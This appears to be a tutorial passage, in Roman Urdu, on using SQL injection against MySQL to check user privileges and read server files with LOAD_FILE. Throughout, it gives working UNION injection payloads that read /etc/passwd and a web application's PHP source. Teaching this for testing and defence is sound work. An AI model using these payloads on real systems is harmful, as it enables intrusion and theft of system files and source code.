### Reading Files

DBMS ke andar mukhtalif tables aur databases se data nikaalne ke ilawa, SQL Injection ko aur bhi bohat se kaamon ke liye istemal kiya ja sakta hai — jaise server par files parhna aur likhna, aur yahan tak ke back-end server par Remote Code Execution (RCE) hasil karna.

---

### Privileges

Data parhna data likhne ke muqablay mein bohat zyada aam hai. Data likhna modern DBMSes mein sirf privileged users tak mehdood hota hai, kyunkay is se system exploitation ho sakti hai. Misaal ke taur par, MySQL mein DB user ke paas `FILE` privilege hona zaroori hai taake kisi file ka content table mein load karke dump kiya ja sake aur files parhi ja sakein. Is liye pehle database ke andar apni user privileges check karte hain taake tay ho sake ke hum back-end server par files parh aur/ya likh saktay hain ya nahi.

#### DB User

Sab se pehle yeh maloom karna hota hai ke database ke andar hum kaun se user hain. Data parhne ke liye hamesha Database Administrator (DBA) privileges ki zaroorat nahi hoti, lekin modern DBMSes mein yeh zyada zaroori hotay ja rahe hain kyunkay aisi privileges sirf DBA ko milti hain. Baqi common databases par bhi yahi rule lagta hai. Agar DBA privileges hon to file-read privileges milne ka imkaan kaafi zyada hota hai; warna privileges check karni parti hain. Apna current DB user maloom karne ke liye yeh queries istemal ho sakti hain:

```sql
SELECT USER()
SELECT CURRENT_USER()
SELECT user from mysql.user

```

Hamara `UNION` injection payload yeh hoga:

```sql
cn' UNION SELECT 1, user(), 3, 4-- -

```

Ya phir:

```sql
cn' UNION SELECT 1, user, 3, 4 from mysql.user-- -

```

Is se hamara current user pata chalta hai, jo is misaal mein `root` hai. Yeh bohat achi baat hai kyunkay `root` user aksar DBA hota hai, jis ke paas bohat si privileges hoti hain.

#### User Privileges

Ab jabke user maloom hai, to dekhte hain ke is user ke paas kaun si privileges hain. Sab se pehle super admin privileges is query se check ki ja sakti hain:

```sql
SELECT super_priv FROM mysql.user

```

Aik baar phir `UNION` payload yeh banega:

```sql
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user-- -

```

Agar DBMS mein bohat se users hon, to sirf current user `root` ki privileges dekhne ke liye `WHERE user="root"` lagaya ja sakta hai:

```sql
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -

```

Query `Y` return karti hai (yaani `YES`), jo superuser privileges ki nishani hai. Hum schema se seedha baqi privileges bhi dump kar saktay hain:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges-- -

```

Is mein sirf `root` ki privileges dekhne ke liye `WHERE grantee="'root'@'localhost'"` shamil kiya ja sakta hai:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -

```

Is se current user ko mili tamam privileges nazar aa jaati hain. Jab `FILE` privilege list mein ho, to is ka matlab hai ke hum files parh saktay hain aur mumkinah taur par likh bhi saktay hain, is liye file reading ki koshish ki ja sakti hai.

---

### LOAD_FILE

Ab jabke maloom hai ke local system files parhne ke liye kaafi privileges hain, to `LOAD_FILE()` function istemal karte hain. MariaDB / MySQL mein `LOAD_FILE()` files se data parhne ke liye use hota hai aur yeh sirf aik argument (file ka naam) leta hai. Misaal ke taur par `/etc/passwd` parhne ki query:

```sql
SELECT LOAD_FILE('/etc/passwd');

```

**Note:** File sirf tab parhi ja sakegi jab MySQL chalane wale OS user ke paas us file ko parhne ki privileges hon.

`UNION` injection ke zariye payload yeh hoga:

```sql
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -

```

Is tarah SQL injection ke zariye `passwd` file ka content parha ja sakta hai. Badqismati se is se application ka source code bhi leak ho sakta hai.

#### Another Example

Agar maloom ho ke current page `search.php` hai aur default Apache webroot `/var/www/html` hai, to `/var/www/html/search.php` ka source code parhne ki koshish is payload se ki ja sakti hai:

```sql
cn' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -

```
